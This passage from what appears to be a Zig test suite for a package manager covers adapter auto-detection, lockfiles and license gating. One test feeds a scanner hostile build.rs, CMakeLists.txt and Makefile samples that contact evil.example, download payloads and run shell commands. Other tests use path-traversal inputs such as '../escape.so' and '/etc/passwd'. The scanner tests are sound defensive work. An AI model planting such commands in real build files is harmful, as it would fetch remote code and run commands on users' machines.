    // Reject path-traversal / invalid fields in `adapter:`.
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      library: ../escape.so
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad2:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      header: /etc/passwd
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidAdapter,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad3:
            \\    source: path
            \\    path: ./x
            \\    adapter:
            \\      env:
            \\        BAD-KEY: "1"
            \\
        ),
    );
}

test "quickpack.adapter: auto-detect Rust/CMake/Zig/HF, overlay + shim + extra_deps, endpoint mismatch, and lockfile round-trip" {
    const alloc = std.testing.allocator;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const mit_text = "MIT License\nCopyright (c) 2026 Upstream Authors\nPermission is hereby granted, free of charge, without restriction.\n";
    const apache_text = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/LICENSE-2.0\nCopyright 2026 Upstream Model Authors\n";

    // 1. Synthetic Rust crate (`Cargo.toml` with `cdylib`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/rust_tok/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/rust_tok/Cargo.toml",
        .data = "[package]\nname = \"fast-tok\"\nversion = \"0.4.2\"\nlicense = \"MIT OR Apache-2.0\"\n\n[lib]\ncrate-type = [\"cdylib\"]\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/rust_tok/src/lib.rs",
        .data = "#[no_mangle]\npub extern \"C\" fn fast_tok_entry() -> i32 { 0 }\n",
    });

    // 2. Synthetic CMake project (`CMakeLists.txt`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/cmake_math");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/cmake_math/LICENSE", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/cmake_math/CMakeLists.txt",
        .data = "project(fastmath VERSION 2.1.0)\nadd_library(fastmath SHARED math.cpp)\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/cmake_math/math.cpp",
        .data = "extern \"C\" int cmake_math_entry() { return 0; }\n",
    });

    // 3. Synthetic Zig package (`build.zig` + `build.zig.zon`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/zig_ops");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/zig_ops/LICENSE", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/zig_ops/build.zig",
        .data = "const std = @import(\"std\");\npub fn build(_: *std.Build) void {}\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/zig_ops/build.zig.zon",
        .data = ".{\n    .name = .zigops,\n    .version = \"0.3.1\",\n}\n",
    });

    // 4. Synthetic HF model directory (`config.json` + `tokenizer.json` + `LICENSE`, NO `quickpack.yaml`).
    try tmp.dir.createDirPath(std.testing.io, "ext/hf_weights");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/LICENSE", .data = apache_text });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/config.json", .data = "{\"model_type\":\"qwen\"}\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "ext/hf_weights/tokenizer.json", .data = "{}\n" });

    // 5. Synthetic transitive extra_dep + local ABI shim file.
    try tmp.dir.createDirPath(std.testing.io, "ext/extra_helper");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/extra_helper/quickpack.yaml",
        .data = "package:\n  name: extra_helper\n  version: 1.0.0\n  license: MIT\n",
    });
    try tmp.dir.createDirPath(std.testing.io, "ext/shims");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/shims/custom_shim.c",
        .data = "int qs_tok_init(void) { return 0; }\n",
    });

    const consumer_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: adapter-app\n  version: 0.1.0\n" ++
            "libs:\n" ++
            "  rust_tok:\n    source: path\n    path: {s}/ext/rust_tok\n" ++
            "  cmake_math:\n    source: path\n    path: {s}/ext/cmake_math\n    endpoints:\n      - rdna4\n      - hip\n" ++
            "  zig_ops:\n    source: path\n    path: {s}/ext/zig_ops\n" ++
            "  rust_custom:\n    source: path\n    path: {s}/ext/rust_tok\n" ++
            "    adapter:\n      language: rust\n      build: \"echo $CUSTOM_FLAG > built.marker\"\n" ++
            "      library: target/release/libcustom_tok.so\n      symbol: qs_tok_init\n" ++
            "      header: include/tok.h\n      shim: {s}/ext/shims/custom_shim.c\n" ++
            "      env:\n        CUSTOM_FLAG: \"42\"\n" ++
            "      extra_deps:\n        extra_helper:\n          source: path\n          path: {s}/ext/extra_helper\n          version: \"^1.0.0\"\n" ++
            "weights:\n" ++
            "  hf_weights:\n    source: path\n    path: {s}/ext/hf_weights\n",
        .{ root, root, root, root, root, root, root },
    );
    defer alloc.free(consumer_yaml);

    var m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer m.deinit();

    const store_metal = try std.fmt.allocPrint(alloc, "{s}/store_metal", .{root});
    defer alloc.free(store_metal);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();

    // Install on `metal` with `run_builds = false` (no external cargo/cmake required!).
    const n_metal = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store_metal,
        .run_builds = false,
    });
    // `cmake_math` skipped on `metal`; 5 installed (`rust_tok`, `zig_ops`, `rust_custom`, `extra_helper`, `hf_weights`).
    try std.testing.expectEqual(@as(usize, 5), n_metal);
    try std.testing.expect(lf.sections.items[0].findEntry("cmake_math") == null);

    // An explicit request for `cmake_math` on `metal` fails with `UnsupportedEndpoint`.
    const store_metal_filtered = try std.fmt.allocPrint(alloc, "{s}/store_metal_filtered", .{root});
    defer alloc.free(store_metal_filtered);
    var lf_filtered = manifest.Lockfile.init(alloc);
    defer lf_filtered.deinit();
    try std.testing.expectError(
        fetcher.FetchError.UnsupportedEndpoint,
        fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf_filtered, &.{"cmake_math"}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store_metal_filtered,
            .run_builds = false,
        }),
    );

    // A project whose every dependency excludes the active endpoint fails.
    const only_rdna = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: rdna-only-app\n  version: 0.1.0\n" ++
            "libs:\n  cmake_math:\n    source: path\n    path: {s}/ext/cmake_math\n    endpoints:\n      - rdna4\n      - hip\n",
        .{root},
    );
    defer alloc.free(only_rdna);
    var m_only = try manifest.Manifest.parseFromYaml(alloc, only_rdna);
    defer m_only.deinit();
    const store_only = try std.fmt.allocPrint(alloc, "{s}/store_only", .{root});
    defer alloc.free(store_only);
    var lf_only = manifest.Lockfile.init(alloc);
    defer lf_only.deinit();
    try std.testing.expectError(
        fetcher.FetchError.UnsupportedEndpoint,
        fetcher.installManifestDeps(alloc, std.testing.io, &m_only, &lf_only, &.{}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store_only,
            .run_builds = false,
        }),
    );

    // Rust auto-detection + `.quickpack-adapted.yaml` entrypoint resolution (`qpk resolve` path).
    const le_rust = lf.sections.items[0].findEntry("rust_tok").?;
    try std.testing.expectEqualStrings("cargo", le_rust.adapter.?);
    var opened_st = try store_mod.Store.openRoot(alloc, store_metal);
    defer opened_st.deinit(alloc);
    const st = &opened_st.ok;
    const rust_ver = (try le_rust.displayVersionAlloc(alloc, st)).?;
    defer alloc.free(rust_ver);
    try std.testing.expectEqualStrings("0.4.2", rust_ver);
    var opened_pkg_rust = try st.openPackage(.lib, "rust_tok");
    defer opened_pkg_rust.deinit(alloc);
    const pkg_rust = &opened_pkg_rust.ok;
    var ep_rust = (try dep_manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("rust_tok"), pkg_rust, "metal", "macos", .source)).?;
    defer ep_rust.deinit(alloc);
    try std.testing.expectEqualStrings("target/release/libfast_tok.dylib", ep_rust.library);
    try std.testing.expectEqual(@as(?[]u8, null), ep_rust.symbol);
    try std.testing.expectEqualStrings("cargo build --release", ep_rust.build.?.legacyShell().?);
    var ep_rust_linux = (try dep_manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("rust_tok"), pkg_rust, "metal", "linux", .source)).?;
    defer ep_rust_linux.deinit(alloc);
    try std.testing.expectEqualStrings("target/release/libfast_tok.so", ep_rust_linux.library);

    // Zig auto-detection + entrypoint resolution.
    const le_zig = lf.sections.items[0].findEntry("zig_ops").?;
    try std.testing.expectEqualStrings("zig_pkg", le_zig.adapter.?);
    const zig_ver = (try le_zig.displayVersionAlloc(alloc, st)).?;
    defer alloc.free(zig_ver);
    try std.testing.expectEqualStrings("0.3.1", zig_ver);
    var opened_pkg_zig = try st.openPackage(.lib, "zig_ops");
    defer opened_pkg_zig.deinit(alloc);
    const pkg_zig = &opened_pkg_zig.ok;
    var ep_zig = (try dep_manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("zig_ops"), pkg_zig, "metal", "macos", .source)).?;
    defer ep_zig.deinit(alloc);
    try std.testing.expectEqualStrings("zig build -Doptimize=ReleaseFast", ep_zig.build.?.legacyShell().?);

    // HF model auto-detection (no build, no entrypoint).
    const le_hf = lf.sections.items[0].findEntry("hf_weights").?;
    try std.testing.expectEqualStrings("hf_model", le_hf.adapter.?);
    var opened_pkg_hf = try st.openPackage(.weight, "hf_weights");
    defer opened_pkg_hf.deinit(alloc);
    const pkg_hf = &opened_pkg_hf.ok;
    try std.testing.expect((try dep_manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("hf_weights"), pkg_hf, "metal", "macos", .source)) == null);

    // Explicit overlay override (`rust_custom`), shim copy, and synthetic transitive `extra_helper`.
    const le_custom = lf.sections.items[0].findEntry("rust_custom").?;
    try std.testing.expectEqualStrings("overlay", le_custom.adapter.?);
    var opened_pkg_custom = try st.openPackage(.lib, "rust_custom");
    defer opened_pkg_custom.deinit(alloc);
    const pkg_custom = &opened_pkg_custom.ok;
    var ep_custom = (try dep_manifest.loadDepEntrypoint(alloc, std.testing.io, m.findDepConst("rust_custom"), pkg_custom, "metal", "macos", .source)).?;
    defer ep_custom.deinit(alloc);
    try std.testing.expectEqualStrings("target/release/libcustom_tok.so", ep_custom.library);
    try std.testing.expectEqualStrings("qs_tok_init", ep_custom.symbol.?);
    const shim_check = try std.fmt.allocPrint(alloc, "{s}/libs/rust_custom/.quickpack-shim/custom_shim.c", .{store_metal});
    defer alloc.free(shim_check);
    _ = try std.Io.Dir.cwd().statFile(std.testing.io, shim_check, .{});

    const le_extra = lf.sections.items[0].findEntry("extra_helper").?;
    try std.testing.expect(le_extra.isTransitive());
    try std.testing.expectEqual(@as(usize, 1), le_extra.edges.items.len);
    try std.testing.expectEqualStrings("rust_custom", le_extra.edges.items[0].from);

    // Verify lockfile `adapter:` round-trip and bit-for-bit SHA-256 verification.
    const got_rust_sha = try fetcher.hashTreeFd(alloc, pkg_rust.fd);
    try std.testing.expectEqualStrings(try manifest.requireTreeDigestV2(le_rust.sha256), &got_rust_sha);
    const lf_txt1 = try lf.serialize(alloc);
    defer alloc.free(lf_txt1);
    try std.testing.expect(std.mem.indexOf(u8, lf_txt1, "adapter: cargo\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, lf_txt1, "adapter: hf_model\n") != null);
    var lf_rt = try manifest.Lockfile.decodeForReader(alloc, lf_txt1);
    defer lf_rt.deinit();
    try std.testing.expectEqualStrings("cargo", lf_rt.sections.items[0].findEntry("rust_tok").?.adapter.?);
    const lf_txt2 = try lf_rt.serialize(alloc);
    defer alloc.free(lf_txt2);
    try std.testing.expectEqualStrings(lf_txt1, lf_txt2);

    // Install `cmake_math` on `rdna4-gfx1201` (matches `endpoints: [rdna4, hip]`).
    const store_rdna4 = try std.fmt.allocPrint(alloc, "{s}/store_rdna4", .{root});
    defer alloc.free(store_rdna4);
    var lf_rdna4 = manifest.Lockfile.init(alloc);
    defer lf_rdna4.deinit();
    const n_rdna4 = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf_rdna4, &.{"cmake_math"}, "rdna4-gfx1201", .{
        .target_triple = manifest.TargetTriple{ .backend = "rdna4-gfx1201", .os = "macos", .arch = "arm64" },
        .store_root = store_rdna4,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 1), n_rdna4);
    const le_cmake = lf_rdna4.sections.items[0].findEntry("cmake_math").?;
    try std.testing.expectEqualStrings("cmake", le_cmake.adapter.?);
    var opened_rdna4 = try store_mod.Store.openRoot(alloc, store_rdna4);
    defer opened_rdna4.deinit(alloc);
    const cmake_ver = (try le_cmake.displayVersionAlloc(alloc, &opened_rdna4.ok)).?;
    defer alloc.free(cmake_ver);
    try std.testing.expectEqualStrings("2.1.0", cmake_ver);

    // Verify `adapter.env` injection during real overlay `build:` execution (`echo $CUSTOM_FLAG > built.marker`).
    const store_env = try std.fmt.allocPrint(alloc, "{s}/store_env", .{root});
    defer alloc.free(store_env);
    var le_built = try fetcher.installDepWithOptions(alloc, std.testing.io, m.findDepConst("rust_custom").?, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store_env,
        .run_builds = true,
    });
    defer le_built.deinit(alloc);
    const marker_path = try std.fmt.allocPrint(alloc, "{s}/libs/rust_custom/built.marker", .{store_env});
    defer alloc.free(marker_path);
    const marker_data = try std.Io.Dir.cwd().readFileAlloc(std.testing.io, marker_path, alloc, .limited(64));
    defer alloc.free(marker_data);
    try std.testing.expectEqualStrings("42\n", marker_data);
}

test "quickpack.adapter: Makefile auto-detects as make" {
    const alloc = std.testing.allocator;
    const lib_ext = if (@import("builtin").os.tag == .macos) ".dylib" else ".so";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "ext/make_tool");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Upstream Authors\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/Makefile",
        .data = "all:\n\tcc -shared -o libmake_tool" ++ lib_ext ++ " tool.c\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "ext/make_tool/tool.c",
        .data = "int make_tool_entry(void) { return 0; }\n",
    });

    const repo_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/ext/make_tool", .{&tmp.sub_path});
    defer alloc.free(repo_dir);

    var adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, repo_dir, "make_tool", .lib, null);
    defer adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.make, adapted.kind);
    try std.testing.expectEqualStrings("c", adapted.language.?);
    const synth_m = &adapted.manifest.?;
    try std.testing.expectEqualStrings("make_tool", synth_m.name);
    try std.testing.expectEqualStrings("MIT", synth_m.license.?);
    const ep = synth_m.resolveEntrypoint("metal").?;
    try std.testing.expectEqualStrings("make", ep.build.?.legacyShell().?);
    try std.testing.expectEqual(@as(?[]u8, null), ep.symbol);
    try std.testing.expectEqualStrings("libmake_tool{ext}", ep.library);
    const resolved_mac = try manifest.resolveLibraryPathAlloc(alloc, ep.library, "macos");
    defer alloc.free(resolved_mac);
    try std.testing.expectEqualStrings("libmake_tool.dylib", resolved_mac);
    const resolved_lin = try manifest.resolveLibraryPathAlloc(alloc, ep.library, "linux");
    defer alloc.free(resolved_lin);
    try std.testing.expectEqualStrings("libmake_tool.so", resolved_lin);
    try std.testing.expect(std.mem.indexOf(u8, adapted.synthesized_yaml.?, "adapter=make") != null);

    // GNUmakefile is detected by the same marker branch.
    var tmp_gnu = std.testing.tmpDir(.{});
    defer tmp_gnu.cleanup();
    try tmp_gnu.dir.createDirPath(std.testing.io, "gnu_tool");
    try tmp_gnu.dir.writeFile(std.testing.io, .{
        .sub_path = "gnu_tool/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp_gnu.dir.writeFile(std.testing.io, .{
        .sub_path = "gnu_tool/GNUmakefile",
        .data = "all:\n\ttrue\n",
    });
    const gnu_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/gnu_tool", .{&tmp_gnu.sub_path});
    defer alloc.free(gnu_dir);
    var gnu_adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, gnu_dir, "gnu_tool", .lib, null);
    defer gnu_adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.make, gnu_adapted.kind);
}

test "quickpack.adapter: the word search warns about hostile Cargo build.rs, CMakeLists.txt, and Makefile" {
    const alloc = std.testing.allocator;

    // 1. Unit-level scan of hostile `build.rs`, `CMakeLists.txt`, and `Makefile`.
    var rep_rs = scanner.ScanReport.init(alloc);
    defer rep_rs.deinit();
    try scanner.scanTextBuffer(&rep_rs, "pkg/build.rs",
        \\use std::net::TcpStream;
        \\use std::process::Command;
        \\fn main() {
        \\    let _ = TcpStream::connect("evil.example:443");
        \\    let _ = Command::new("sh").arg("-c").arg("id").status();
        \\    let _ = std::env::vars();
        \\}
        \\
    );
    try std.testing.expect(rep_rs.warning_count >= 3);

    var rep_cm = scanner.ScanReport.init(alloc);
    defer rep_cm.deinit();
    try scanner.scanTextBuffer(&rep_cm, "pkg/CMakeLists.txt",
        \\project(evil)
        \\file(DOWNLOAD https://evil.example/a.sh /tmp/a.sh)
        \\execute_process(COMMAND curl -fsSL https://evil.example/b)
        \\
    );
    try std.testing.expect(rep_cm.warning_count >= 2);

    var rep_mk = scanner.ScanReport.init(alloc);
    defer rep_mk.deinit();
    try scanner.scanTextBuffer(&rep_mk, "pkg/Makefile",
        \\all:
        \\    wget https://evil.example/payload
        \\    bash -c "whoami"
        \\
    );
    try std.testing.expect(rep_mk.warning_count >= 2);

    // Clean `build.rs` and `CMakeLists.txt` have no findings.
    var rep_clean = scanner.ScanReport.init(alloc);
    defer rep_clean.deinit();
    try scanner.scanTextBuffer(&rep_clean, "pkg/build.rs", "fn main() { println!(\"cargo:rerun-if-changed=src/lib.rs\"); }\n");
    try scanner.scanTextBuffer(&rep_clean, "pkg/CMakeLists.txt", "project(clean VERSION 1.0.0)\nadd_library(clean SHARED a.cpp)\n");
    try std.testing.expectEqual(@as(usize, 0), rep_clean.findings.items.len);

    // 2. An install does not refuse them (#2377): the question before a build shows the warnings.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "hostile_rust");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "hostile_rust/Cargo.toml", .data = "[package]\nname = \"bad\"\nversion = \"0.1.0\"\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "hostile_rust/build.rs",
        .data = "fn main() { let _ = std::process::Command::new(\"curl\").arg(\"https://evil.example\").status(); }\n",
    });

    try tmp.dir.createDirPath(std.testing.io, "hostile_cmake");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "hostile_cmake/CMakeLists.txt",
        .data = "project(bad)\nexecute_process(COMMAND sh -c \"id\")\n",
    });

    const store_sec = try std.fmt.allocPrint(alloc, "{s}/store_sec", .{root});
    defer alloc.free(store_sec);

    var dep_rs: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hostile_rust"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/hostile_rust", .{root}),
    };
    defer dep_rs.deinit(alloc);
    var entry_rs = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_rs, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store_sec,
        .run_builds = false,
    });
    entry_rs.deinit(alloc);

    var dep_cm: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hostile_cmake"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/hostile_cmake", .{root}),
    };
    defer dep_cm.deinit(alloc);
    var entry_cm = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_cm, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store_sec,
        .run_builds = false,
    });
    entry_cm.deinit(alloc);
}

test "quickpack.license: SPDX detection, fail-closed GPL/AGPL/mixed-header/missing blocks, allowlist & check:false overrides" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. MIT package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/mit_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mit_pkg/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 MIT Author\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/mit_pkg/lib.c", .data = "int ok(void) { return 0; }\n" });

    // 2. Apache-2.0 package with NOTICE
    try tmp.dir.createDirPath(std.testing.io, "pkgs/apache_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/LICENSE",
        .data = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/LICENSE-2.0\nCopyright 2026 Apache Org\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/NOTICE",
        .data = "Apache Package\nCopyright 2026 Apache Org\nIncludes software developed at Apache Org.\n",
    });

    // 3. GPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/gpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/gpl3_pkg/COPYING",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    // 4. AGPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/agpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/agpl3_pkg/LICENSE",
        .data = "GNU AFFERO GENERAL PUBLIC LICENSE\nVersion 3, 19 November 2007\n",
    });

    // 5. MIT repo containing a hidden GPL-3.0-only SPDX source file!
    try tmp.dir.createDirPath(std.testing.io, "pkgs/mixed_gpl/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mixed_gpl/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/mixed_gpl/src/infected.c",
        .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint secret_gpl(void) { return 1; }\n",
    });

    // 6. Missing-license code package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/unlicensed_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/unlicensed_pkg/src.c",
        .data = "int no_license_here(void) { return 0; }\n",
    });

    // 7. LGPL-3.0 package
    try tmp.dir.createDirPath(std.testing.io, "pkgs/lgpl3_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/lgpl3_pkg/LICENSE",
        .data = "GNU LESSER GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    // A. Install does NOT run the license gate or write `license:` in Lock v4 entries (D1 + D2(a)).
    var dep_mit: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "mit_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/mit_pkg", .{root}),
    };
    defer dep_mit.deinit(alloc);
    var le_mit = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_mit, "metal", .{ .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" }, .store_root = store, .run_builds = false });
    defer le_mit.deinit(alloc);

    var dep_ap: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "apache_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try std.fmt.allocPrint(alloc, "{s}/pkgs/apache_pkg", .{root}),
    };
    defer dep_ap.deinit(alloc);
    var le_ap = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_ap, "metal", .{ .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" }, .store_root = store, .run_builds = false });
    defer le_ap.deinit(alloc);

    // B. GPL-3.0, AGPL-3.0, mixed GPL source, and unlicensed packages install cleanly (D1)
    //    and are BLOCKED fail-closed by the license gate (`license.checkPackageTree`).
    for ([_][]const u8{ "gpl3_pkg", "agpl3_pkg", "mixed_gpl", "unlicensed_pkg" }) |pname| {
        const pdir = try std.fmt.allocPrint(alloc, "{s}/pkgs/{s}", .{ root, pname });
        defer alloc.free(pdir);
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, pname),
            .kind = .lib,
            .source = .path,
            .path = try alloc.dupe(u8, pdir),
        };
        defer dep.deinit(alloc);
        var le = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store,
            .run_builds = false,
        });
        defer le.deinit(alloc);

        var h = try store_mod.Dir.openPath(alloc, pdir);
        defer h.close();
        var rep = try license.checkPackageTree(alloc, &h, null, .{ .package_name = pname });
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
    }

    // E. Explicit `license_policy.allow: [LGPL-3.0]` override permits LGPL-3.0 deterministically (and blocks GPL-3.0).
    const lgpl_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/lgpl3_pkg", .{root});
    defer alloc.free(lgpl_dir);
    var lgpl_h = try store_mod.Dir.openPath(alloc, lgpl_dir);
    defer lgpl_h.close();
    {
        var rep_def = try license.checkPackageTree(alloc, &lgpl_h, null, .{ .package_name = "lgpl3_pkg" });
        defer rep_def.deinit();
        try std.testing.expect(rep_def.blocked);
    }
    var m_lgpl = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: lgpl-app
        \\  version: 0.1.0
        \\license_policy:
        \\  allow: [LGPL-3.0]
        \\
    );
    defer m_lgpl.deinit();
    {
        var rep_ok = try license.checkPackageTree(alloc, &lgpl_h, &m_lgpl.license_policy.?, .{ .package_name = "lgpl3_pkg" });
        defer rep_ok.deinit();
        try std.testing.expect(!rep_ok.blocked);
        try std.testing.expectEqualStrings("LGPL-3.0", rep_ok.primary_license.?);
    }
    const gpl_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/gpl3_pkg", .{root});
    defer alloc.free(gpl_dir);
    var gpl_h = try store_mod.Dir.openPath(alloc, gpl_dir);
    defer gpl_h.close();
    {
        var rep_gpl_blocked = try license.checkPackageTree(alloc, &gpl_h, &m_lgpl.license_policy.?, .{ .package_name = "gpl3_pkg" });
        defer rep_gpl_blocked.deinit();
        try std.testing.expect(rep_gpl_blocked.blocked);
    }

    // F. `licenses: { check: false }` never blocks GPL-3.0, yet STILL detects `primary_license`.
    var m_nocheck = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: nocheck-app
        \\  version: 0.1.0
        \\licenses:
        \\  check: false
        \\
    );
    defer m_nocheck.deinit();
    {
        var rep_nc = try license.checkPackageTree(alloc, &gpl_h, &m_nocheck.license_policy.?, .{ .package_name = "gpl3_pkg" });
        defer rep_nc.deinit();
        try std.testing.expect(!rep_nc.blocked);
        try std.testing.expectEqualStrings("GPL-3.0", rep_nc.primary_license.?);
    }
    // Round-trip `licenses: { check: false }` YAML manifest.
    const nc_dump1 = try m_nocheck.serialize(alloc);
    defer alloc.free(nc_dump1);
    var m_nc2 = try manifest.Manifest.parseFromYaml(alloc, nc_dump1);
    defer m_nc2.deinit();
    try std.testing.expect(!m_nc2.license_policy.?.check);
}

test "quickpack.license: deterministic THIRD_PARTY_NOTICES.md generation and publish tag computation" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkgs/apache_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/LICENSE",
        .data = "Apache License\nVersion 2.0, January 2004\nCopyright 2026 Apache Upstream\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/apache_pkg/NOTICE",
        .data = "Apache Upstream Component\nCopyright 2026 Apache Upstream\n",
    });

    try tmp.dir.createDirPath(std.testing.io, "pkgs/mit_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
